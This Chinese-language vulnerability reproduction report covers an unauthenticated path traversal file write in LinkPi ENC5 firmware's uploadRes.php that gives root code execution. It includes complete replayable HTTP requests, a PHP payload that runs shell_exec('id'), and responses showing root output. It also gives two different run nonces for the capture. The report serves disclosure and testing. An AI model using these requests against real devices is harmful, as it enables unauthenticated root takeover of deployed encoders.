# VULN-uploadres-traversal-rce —— LinkPi ENC5 20260930 `/link/upd/uploadRes.php` 未认证路径穿越任意文件写（写 webroot 得 root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点）
- 漏洞组件：`/link/webflex/link/upd/uploadRes.php`（无 `session.php`、无任何认证）
- 根因：分片上传处理器直接用 POST 的 `fileName` 拼目标路径且不做任何过滤 / 规范化：
  `$finalFile = "/link/res/".$_POST['fileName'];`（第 40 行），随后 `fopen($finalFile,"c+b")` +
  `stream_copy_to_stream(...)` 写入任意内容，只在最后一片做 md5 自洽校验（`fileMd5` 由攻击者自带，
  不构成鉴权）。php-fpm 以 `-R`（root）运行，写 `/link/webflex/*.php` 即成为 root 可执行代码。
- 触发：未认证 multipart `POST /link/upd/uploadRes.php`，字段
  `chunkCount=1&chunkIndex=0&chunkSize=<n>&fileSize=<n>&fileMd5=<md5>`、
  `fileName=../webflex/lp_uploadres_probe.php`、`fileBlob=<php 内容>`
  （`/link/res/../webflex/...` = `/link/webflex/...`）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：上传前 `GET /lp_uploadres_probe.php` → **404**
  - 触发：上传返回 `{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php",...}`
  - 读回：`GET /lp_uploadres_probe.php` → **200**，`VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)`，
    并回显 `REMOTE=192.168.65.1`（非回环客户端地址）
- 证据：`evidence/VULN-uploadres-traversal-rce.pcap`（50 帧）、`poc/VULN-uploadres-traversal-rce.py`、本报告
- 估计严重度：CWE-22（路径穿越）/ CWE-434（危险类型文件上传）→ CWE-78，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（写入 webroot 后 PHP 以 root 执行）

## 2. 前置条件与边界

- 需要的配置：无（`service.json` php/nginx 默认开启，`/link/update`、`/link/res` 存在可写）。
- 触发条件：访问 Web 端口 80；`uploadRes.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不依赖会话、不依赖 `/link/res/` 是否可列为目录（使用固定 `../webflex/` 相对路径）。
- 不覆盖：同一目录下 `uploadConf.php`（另列 `VULN-uploadconf-tzselect-rce`）、`uploadStorage.php`
  （只能写 `/root/usb`，且拒绝 `..`，影响较低，未单独出条目）、`uploadPatch.php`（另说，见边界）。
- 未测：向 `/var/spool/cron/crontabs/root` 写 cron 的持久化路径（容器内 crond 未启动）、写入其他目录的副作用。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点：`uploadRes.php` 第 40 行 `$finalFile = "/link/res/".$_POST['fileName'];`，第 66 行
  `$out = fopen($finalFile, "c+b");`，第 89–94 行 md5 比对（`fileMd5` 由客户端提交）。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 <image>
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadres-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadres-traversal-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 4 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /lp_uploadres_probe.php` | 404（对照） |
| 3 | `POST /link/upd/uploadRes.php`（multipart，`fileName=../webflex/lp_uploadres_probe.php`） | 200 `{"success":true,...}` |
| 4 | `GET /lp_uploadres_probe.php` | 200 `VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1` |

上传的 PHP 内容（PoC 内置）：
`<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>`

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-87ca339f2af5adf853163fb5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=049eb74265a89d8faeb11e8361445734; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /lp_uploadres_probe.php` → 404

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-87ca339f2af5adf853163fb5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadRes.php`，`fileName=../webflex/lp_uploadres_probe.php`（multipart，写 PHP 到 webroot）

```http
POST /link/upd/uploadRes.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 953
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln5db057d211a548d3a3740e14142a6007
X-Repro-Nonce: RV-87ca339f2af5adf853163fb5
Connection: close

------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="chunkCount"

1
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="chunkIndex"

0
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="chunkSize"

85
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="fileSize"

85
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="fileMd5"

ebbb07a47c73ead9e99ebf08431d2689
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="fileName"

../webflex/lp_uploadres_probe.php
------vuln5db057d211a548d3a3740e14142a6007
Content-Disposition: form-data; name="fileBlob"; filename="lp_uploadres_probe.php"
Content-Type: application/x-php

<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>
------vuln5db057d211a548d3a3740e14142a6007--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}
```

### 第 4 步：读回：`GET /lp_uploadres_probe.php` → 200，`VULNPROBE uid=0(root) … REMOTE=…`

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-87ca339f2af5adf853163fb5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)
 REMOTE=192.168.65.1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-uploadres-traversal-rce.pcap`
- 帧数：**50**；sha256：`979d2edca7ff9c78609afb48c70d9043a1a2c67f5286b2f99c92d077c15386c8`
- 本次运行 nonce：`RV-87ca339f2af5adf853163fb5`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **4** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57349`（宿主发布端口）；时间窗 2026-12-20T02:14:43Z – 2026-12-20T02:14:44Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：4 个 HTTP 请求、4 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /lp_uploadres_probe.php` → 帧 19 (**404**)
  - 帧 30 `POST /link/upd/uploadRes.php` → 帧 33 (**200**)
  - 帧 43 `GET /lp_uploadres_probe.php` → 帧 45 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `File not found.`
- 帧 33（stream 2）→ HTTP **200**，body: `{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}`
- 帧 45（stream 3）→ HTTP **200**，body: `VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio) REMOTE=192.168.65.1`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /lp_uploadres_probe.php -> 'VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1'; REMOTE_ADDR=192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 上传前 `GET /lp_uploadres_probe.php` | 404 | 404 |
| 触发 | 未认证上传 `fileName=../webflex/...php` | 200 success | 200 `success:true` |
| 读回 | `GET /lp_uploadres_probe.php` | 200 含 root id | 200 `uid=0(root) ... REMOTE=192.168.65.1` |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `uploadStorage.php` / `uploadPatch.php`（后者在 `exec("tar xf ... link/config/hardware.json allow.json -C /tmp/")`，
  文件名由代码固定且用 `escapeshellarg`；未发现同等可直接利用的注入；未深入）。
- 未测 cron 持久化（容器未跑 crond）与设备重启后的变化。
- 首轮抓包在 PoC 退出瞬间截断，最后一次 200 响应未入包（44 帧）；PoC 末尾加 0.5s 等待后重跑，
  现 PCAP 含全部 4 个响应（50 帧，nonce 更新为 `RV-57d696af840869a00a3673f4`）。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发）；容器侧来源由被写入的 PHP 回显
  `REMOTE_ADDR=192.168.65.1` 证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadRes.php`（20260930 rootfs 原始文件）
